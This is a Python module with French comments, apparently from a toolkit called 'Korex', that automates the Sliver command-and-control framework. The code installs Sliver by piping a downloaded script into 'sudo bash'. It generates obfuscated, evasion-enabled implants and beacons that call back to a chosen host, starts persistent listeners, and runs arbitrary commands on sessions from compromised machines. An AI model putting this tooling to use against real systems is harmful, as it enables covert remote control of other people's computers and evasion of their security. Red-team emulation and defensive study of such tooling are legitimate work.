#!/usr/bin/env python3
# Korex - Sliver C2 Integration
# https://github.com/BishopFox/sliver

import os
import sys
import json
import time
import subprocess
import threading
from typing import Dict, List, Optional, Any
from pathlib import Path

# Ajouter le chemin Korex
KOREX_PATH = "/usr/share/korex"
if os.path.exists(KOREX_PATH):
    sys.path.insert(0, KOREX_PATH)

try:
    from utils.ascii_art import print_success, print_error, print_info, print_warning
    from utils.helpers import get_timestamp, ensure_dir, random_string
    from utils.subprocess_wrapper import safe_subprocess, run_in_background
except ImportError:
    # Fallback
    def print_success(msg): print(f"✅ {msg}")
    def print_error(msg): print(f"❌ {msg}")
    def print_info(msg): print(f"ℹ️ {msg}")
    def print_warning(msg): print(f"⚠️ {msg}")
    def get_timestamp(): 
        from datetime import datetime
        return datetime.now().strftime("%Y%m%d_%H%M%S")
    def ensure_dir(path): 
        os.makedirs(path, exist_ok=True)
        return path
    def random_string(l=8): 
        import random, string
        return ''.join(random.choices(string.ascii_letters + string.digits, k=l))

class SliverAPI:
    """
    Intégration avec Sliver C2 (open source)
    Permet de générer des implants, gérer des sessions, et contrôler un serveur Sliver
    """
    
    def __init__(self, config_path: Optional[str] = None):
        """
        Initialise l'API Sliver
        
        Args:
            config_path: Chemin vers la configuration Sliver (optionnel)
        """
        self.name = "Sliver C2"
        self.description = "Cross-platform adversary emulation framework"
        
        # Chemins des binaires
        self.server_path = self._find_binary("sliver-server")
        self.client_path = self._find_binary("sliver-client")
        self.sliver_path = self._find_binary("sliver")
        
        # Configuration
        self.config_dir = "/etc/korex/sliver"
        self.data_dir = "/usr/share/korex/data/sliver"
        self.config_file = config_path or f"{self.config_dir}/config.json"
        
        # État
        self.server_process = None
        self.server_running = False
        self.server_port = 31337
        self.sessions = []
        self.listeners = []
        self.operators = []
        
        # Créer les répertoires
        ensure_dir(self.config_dir)
        ensure_dir(self.data_dir)
        
        # Vérifier l'installation
        self.installed = self.check_installation()
    
    def _find_binary(self, binary_name: str) -> Optional[str]:
        """
        Trouve le chemin d'un binaire Sliver
        
        Args:
            binary_name: Nom du binaire (sliver-server, sliver-client, sliver)
            
        Returns:
            Optional[str]: Chemin complet ou None
        """
        # Chemins possibles
        possible_paths = [
            f"/usr/bin/{binary_name}",
            f"/usr/local/bin/{binary_name}",
            f"/opt/sliver/{binary_name}",
            f"/root/go/bin/{binary_name}",
            os.path.expanduser(f"~/go/bin/{binary_name}")
        ]
        
        for path in possible_paths:
            if os.path.exists(path) and os.access(path, os.X_OK):
                return path
        
        # Chercher dans le PATH
        import shutil
        return shutil.which(binary_name)
    
    def check_installation(self) -> bool:
        """
        Vérifie si Sliver est installé
        
        Returns:
            bool: True si installé
        """
        if self.server_path or self.client_path or self.sliver_path:
            print_success("Sliver C2 détecté")
            return True
        else:
            print_warning("Sliver C2 non trouvé")
            return False
    
    def install(self, version: str = "latest") -> bool:
        """
        Installe Sliver automatiquement
        
        Args:
            version: Version à installer (latest, stable, ou version spécifique)
            
        Returns:
            bool: True si installation réussie
        """
        print_info("Installation de Sliver C2...")
        
        try:
            if version == "latest":
                # Installation avec le script officiel
                cmd = "curl https://sliver.sh/install | sudo bash"
                result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
                
                if result.returncode == 0:
                    # Re-vérifier les chemins
                    self.server_path = self._find_binary("sliver-server")
                    self.client_path = self._find_binary("sliver-client")
                    self.sliver_path = self._find_binary("sliver")
                    
                    if self.check_installation():
                        print_success("Sliver C2 installé avec succès")
                        return True
                    else:
                        print_warning("Installation terminée mais binaires non trouvés")
                        return False
                else:
                    print_error(f"Échec installation: {result.stderr}")
                    return False
            else:
                # Installation version spécifique (à implémenter)
                print_info("Installation version spécifique non implémentée")
                return False
                
        except Exception as e:
            print_error(f"Erreur installation: {e}")
            return False
    
    def start_server(self, port: int = 31337, daemon: bool = True) -> bool:
        """
        Démarre le serveur Sliver
        
        Args:
            port: Port d'écoute
            daemon: Démarrer en arrière-plan
            
        Returns:
            bool: True si serveur démarré
        """
        if not self.installed:
            print_error("Sliver n'est pas installé")
            return False
        
        if self.server_running:
            print_warning("Serveur Sliver déjà en cours d'exécution")
            return True
        
        print_info(f"Démarrage du serveur Sliver sur le port {port}...")
        
        try:
            if self.server_path:
                cmd = [self.server_path, "daemon", "--port", str(port), "--lhost", "0.0.0.0"]
            elif self.sliver_path:
                cmd = [self.sliver_path, "server", "daemon", "--port", str(port)]
            else:
                print_error("Binaire Sliver non trouvé")
                return False
            
            if daemon:
                # Démarrer en arrière-plan
                self.server_process = subprocess.Popen(
                    cmd,
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.DEVNULL,
                    stdin=subprocess.DEVNULL
                )
                self.server_running = True
                self.server_port = port
                print_success(f"Serveur Sliver démarré (PID: {self.server_process.pid})")
            else:
                # Mode interactif (bloquant)
                subprocess.run(cmd)
            
            return True
            
        except Exception as e:
            print_error(f"Erreur démarrage serveur: {e}")
            return False
    
    def stop_server(self) -> bool:
        """
        Arrête le serveur Sliver
        
        Returns:
            bool: True si serveur arrêté
        """
        if not self.server_running or not self.server_process:
            print_warning("Aucun serveur en cours d'exécution")
            return True
        
        try:
            self.server_process.terminate()
            self.server_process.wait(timeout=5)
            self.server_running = False
            print_success("Serveur Sliver arrêté")
            return True
        except Exception as e:
            print_error(f"Erreur arrêt serveur: {e}")
            return False
    
    def generate_implant(self, 
                         os_type: str = "windows",
                         arch: str = "amd64",
                         lhost: str = "127.0.0.1",
                         lport: int = 4444,
                         format: str = "exe",
                         name: Optional[str] = None,
                         obfuscate: bool = True,
                         evasion: bool = True,
                         debug: bool = False) -> Optional[str]:
        """
        Génère un implant Sliver
        
        Args:
            os_type: windows, linux, darwin (macos)
            arch: amd64, 386, arm64
            lhost: IP du serveur C2
            lport: Port du serveur C2
            format: exe, dll, so, dylib, raw, shellcode
            name: Nom de l'implant
            obfuscate: Activer l'obfuscation
            evasion: Activer les techniques d'évasion
            debug: Mode debug
            
        Returns:
            Optional[str]: Chemin du fichier généré
        """
        if not self.installed:
            print_error("Sliver n'est pas installé")
            return None
        
        # Générer un nom si non fourni
        if not name:
            name = f"implant_{get_timestamp()}_{random_string(4)}"
        
        output_file = f"{self.data_dir}/{name}.{format}"
        
        print_info(f"Génération de l'implant {name} ({os_type}/{arch})...")
        
        try:
            # Construire la commande
            if self.client_path:
                cmd = [self.client_path]
            elif self.sliver_path:
                cmd = [self.sliver_path, "client"]
            else:
                print_error("Client Sliver non trouvé")
                return None
            
            cmd.extend(["generate"])
            cmd.extend(["--os", os_type])
            cmd.extend(["--arch", arch])
            cmd.extend(["--lhost", lhost])
            cmd.extend(["--lport", str(lport)])
            cmd.extend(["--format", format])
            cmd.extend(["--save", output_file])
            cmd.extend(["--name", name])
            
            if obfuscate:
                cmd.append("--obfuscate")
            
            if evasion:
                cmd.append("--evasion")
            
            if debug:
                cmd.append("--debug")
            
            # Ajouter des options avancées
            cmd.extend(["--reconnect", "60"])  # Reconnexion toutes les 60 secondes
            cmd.extend(["--max-errors", "1000"])
            
            # Exécuter
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=60)
            
            if result.returncode == 0 and os.path.exists(output_file):
                file_size = os.path.getsize(output_file)
                print_success(f"Implant généré: {output_file} ({file_size} bytes)")
                
                # Sauvegarder les métadonnées
                metadata = {
                    "name": name,
                    "os": os_type,
                    "arch": arch,
                    "lhost": lhost,
                    "lport": lport,
                    "format": format,
                    "size": file_size,
                    "generated": get_timestamp(),
                    "obfuscate": obfuscate,
                    "evasion": evasion
                }
                
                meta_file = f"{self.data_dir}/{name}.json"
                with open(meta_file, 'w') as f:
                    json.dump(metadata, f, indent=2)
                
                return output_file
            else:
                print_error(f"Échec génération: {result.stderr}")
                return None
                
        except subprocess.TimeoutExpired:
            print_error("Timeout génération implant")
            return None
        except Exception as e:
            print_error(f"Erreur: {e}")
            return None
    
    def generate_beacon(self,
                        os_type: str = "windows",
                        arch: str = "amd64",
                        lhost: str = "127.0.0.1",
                        lport: int = 4444,
                        jitter: int = 30,
                        interval: int = 60) -> Optional[str]:
        """
        Génère un implant en mode beacon (avec jitter)
        
        Args:
            os_type: windows, linux, darwin
            arch: amd64, 386, arm64
            lhost: IP du serveur C2
            lport: Port du serveur C2
            jitter: Pourcentage de jitter (ex: 30)
            interval: Intervalle de base en secondes
            
        Returns:
            Optional[str]: Chemin du fichier généré
        """
        name = f"beacon_{get_timestamp()}"
        output_file = f"{self.data_dir}/{name}.exe"
        
        print_info(f"Génération du beacon (jitter={jitter}%, interval={interval}s)...")
        
        try:
            if self.client_path:
                cmd = [self.client_path, "generate"]
            else:
                cmd = [self.sliver_path, "client", "generate"]
            
            cmd.extend(["--os", os_type])
            cmd.extend(["--arch", arch])
            cmd.extend(["--lhost", lhost])
            cmd.extend(["--lport", str(lport)])
            cmd.extend(["--format", "exe"])
            cmd.extend(["--save", output_file])
            cmd.extend(["--name", name])
            cmd.extend(["--beacon"])  # Mode beacon
            cmd.extend(["--jitter", str(jitter)])
            cmd.extend(["--interval", str(interval)])
            
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=60)
            
            if result.returncode == 0 and os.path.exists(output_file):
                print_success(f"Beacon généré: {output_file}")
                return output_file
            else:
                print_error(f"Échec génération: {result.stderr}")
                return None
                
        except Exception as e:
            print_error(f"Erreur: {e}")
            return None
    
    def list_sessions(self, refresh: bool = True) -> List[Dict]:
        """
        Liste les sessions Sliver actives
        
        Args:
            refresh: Forcer le rafraîchissement
            
        Returns:
            List[Dict]: Liste des sessions
        """
        if refresh:
            self.update_sessions()
        
        return self.sessions
    
    def update_sessions(self) -> List[Dict]:
        """
        Met à jour la liste des sessions
        
        Returns:
            List[Dict]: Sessions mises à jour
        """
        try:
            if self.client_path:
                cmd = [self.client_path, "sessions", "--json"]
            else:
                cmd = [self.sliver_path, "client", "sessions", "--json"]
            
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=10)
            
            if result.returncode == 0:
                try:
                    data = json.loads(result.stdout)
                    self.sessions = data.get('sessions', [])
                    
                    # Ajouter des informations supplémentaires
                    for session in self.sessions:
                        session['framework'] = 'sliver'
                        session['last_seen'] = time.time()
                    
                except json.JSONDecodeError:
                    # Fallback: parsing manuel
                    self._parse_sessions_manual(result.stdout)
            else:
                print_warning("Impossible de récupérer les sessions")
            
        except Exception as e:
            print_error(f"Erreur mise à jour sessions: {e}")
        
        return self.sessions
    
    def _parse_sessions_manual(self, output: str):
        """Parse manuellement la sortie des sessions"""
        self.sessions = []
        lines = output.strip().split('\n')
        
        for line in lines:
            if 'SESSION' in line or 'ID' in line:
                continue
            parts = line.split()
            if len(parts) >= 4:
                session = {
                    'id': parts[0],
                    'name': parts[1] if len(parts) > 1 else 'unknown',
                    'transport': parts[2] if len(parts) > 2 else 'unknown',
                    'remote': parts[3] if len(parts) > 3 else 'unknown',
                    'username': parts[4] if len(parts) > 4 else 'unknown',
                    'framework': 'sliver',
                    'last_seen': time.time()
                }
                self.sessions.append(session)
    
    def interact_session(self, session_id: str, command: Optional[str] = None) -> Optional[str]:
        """
        Interagit avec une session spécifique
        
        Args:
            session_id: ID de la session
            command: Commande à exécuter (None pour mode interactif)
            
        Returns:
            Optional[str]: Résultat de la commande
        """
        if not self.sessions:
            self.update_sessions()
        
        # Vérifier que la session existe
        session_exists = any(s.get('id') == session_id for s in self.sessions)
        if not session_exists:
            print_error(f"Session {session_id} non trouvée")
            return None
        
        try:
            if command:
                # Exécuter une commande spécifique
                if self.client_path:
                    cmd = [self.client_path, "interact", session_id, "--execute", command]
                else:
                    cmd = [self.sliver_path, "client", "interact", session_id, "--execute", command]
                
                result = subprocess.run(cmd, capture_output=True, text=True, timeout=30)
                return result.stdout
            else:
                # Mode interactif
                print_info(f"Connexion à la session {session_id} (tapez 'exit' pour quitter)")
                
                if self.client_path:
                    cmd = [self.client_path, "interact", session_id]
                else:
                    cmd = [self.sliver_path, "client", "interact", session_id]
                
                subprocess.run(cmd)
                return None
                
        except subprocess.TimeoutExpired:
            print_error("Timeout")
            return None
        except Exception as e:
            print_error(f"Erreur: {e}")
            return None
    
    def kill_session(self, session_id: str) -> bool:
        """
        Tue une session spécifique
        
        Args:
            session_id: ID de la session
            
        Returns:
            bool: True si tuée
        """
        try:
            if self.client_path:
                cmd = [self.client_path, "sessions", "--kill", session_id]
            else:
                cmd = [self.sliver_path, "client", "sessions", "--kill", session_id]
            
            result = subprocess.run(cmd, capture_output=True, text=True)
            
            if result.returncode == 0:
                print_success(f"Session {session_id} tuée")
                self.update_sessions()
                return True
            else:
                print_error(f"Échec: {result.stderr}")
                return False
                
        except Exception as e:
            print_error(f"Erreur: {e}")
            return False
    
    def list_listeners(self) -> List[Dict]:
        """
        Liste les listeners actifs
        
        Returns:
            List[Dict]: Liste des listeners
        """
        try:
            if self.client_path:
                cmd = [self.client_path, "listeners", "--json"]
            else:
                cmd = [self.sliver_path, "client", "listeners", "--json"]
            
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=10)
            
            if result.returncode == 0:
                try:
                    data = json.loads(result.stdout)
                    self.listeners = data.get('listeners', [])
                except:
                    self.listeners = []
            else:
                self.listeners = []
            
        except Exception:
            self.listeners = []
        
        return self.listeners
    
    def start_listener(self, 
                       lhost: str = "0.0.0.0",
                       lport: int = 443,
                       protocol: str = "https") -> bool:
        """
        Démarre un listener
        
        Args:
            lhost: IP d'écoute
            lport: Port d'écoute
            protocol: http, https, mtls, dns
            
        Returns:
            bool: True si démarré
        """
        print_info(f"Démarrage listener {protocol}://{lhost}:{lport}...")
        
        try:
            if self.client_path:
                cmd = [self.client_path, "listeners", "start"]
            else:
                cmd = [self.sliver_path, "client", "listeners", "start"]
            
            cmd.extend(["--lhost", lhost])
            cmd.extend(["--lport", str(lport)])
            cmd.extend(["--protocol", protocol])
            cmd.append("--persistent")
            
            # Démarrer en arrière-plan
            subprocess.Popen(
                cmd,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL
            )
            
            print_success(f"Listener démarré")
            return True
            
        except Exception as e:
            print_error(f"Erreur: {e}")
            return False
    
    def stop_listener(self, listener_id: str) -> bool:
        """
        Arrête un listener
        
        Args:
            listener_id: ID du listener
            
        Returns:
            bool: True si arrêté
        """
        try:
            if self.client_path:
                cmd = [self.client_path, "listeners", "stop", listener_id]
            else:
                cmd = [self.sliver_path, "client", "listeners", "stop", listener_id]
            
            result = subprocess.run(cmd, capture_output=True, text=True)
            
            if result.returncode == 0:
                print_success(f"Listener {listener_id} arrêté")
                return True
            else:
                print_error(f"Échec: {result.stderr}")
                return False
                
        except Exception as e:
            print_error(f"Erreur: {e}")
            return False
    
    def get_implant_info(self, implant_name: str) -> Optional[Dict]:
        """
        Récupère les informations d'un implant
        
        Args:
            implant_name: Nom de l'implant
            
        Returns:
            Optional[Dict]: Informations
        """
        meta_file = f"{self.data_dir}/{implant_name}.json"
        
        if os.path.exists(meta_file):
            with open(meta_file, 'r') as f:
                return json.load(f)
        
        return None
    
    def display_status(self):
        """Affiche le statut détaillé"""
        print_info("\n📊 STATUT SLIVER C2")
        print_info("═" * 40)
        
        # Version
        print_info(f"Installé: {'✅' if self.installed else '❌'}")
        print_info(f"Serveur: {'✅' if self.server_running else '❌'}")
        
        if self.server_running:
            print_info(f"Port: {self.server_port}")
        
        # Sessions
        self.update_sessions()
        print_info(f"Sessions actives: {len(self.sessions)}")
        
        for session in self.sessions[:5]:  # Afficher les 5 premières
            print(f"  • {session.get('id')}: {session.get('remote')} ({session.get('username')})")
        
        if len(self.sessions) > 5:
            print(f"  • ... et {len(self.sessions)-5} autres")
        
        # Listeners
        self.list_listeners()
        print_info(f"Listeners: {len(self.listeners)}")
        
        for listener in self.listeners:
            print(f"  • {listener.get('protocol')}://{listener.get('lhost')}:{listener.get('lport')}")
        
        # Implants générés
        implants = [f for f in os.listdir(self.data_dir) if f.endswith('.exe') or f.endswith('.dll')]
        print_info(f"Implants générés: {len(implants)}")


# Point d'entrée pour test
if __name__ == "__main__":
    sliver = SliverAPI()
    
    if not sliver.installed:
        print_info("Installation de Sliver...")
        sliver.install()
    
    sliver.display_status()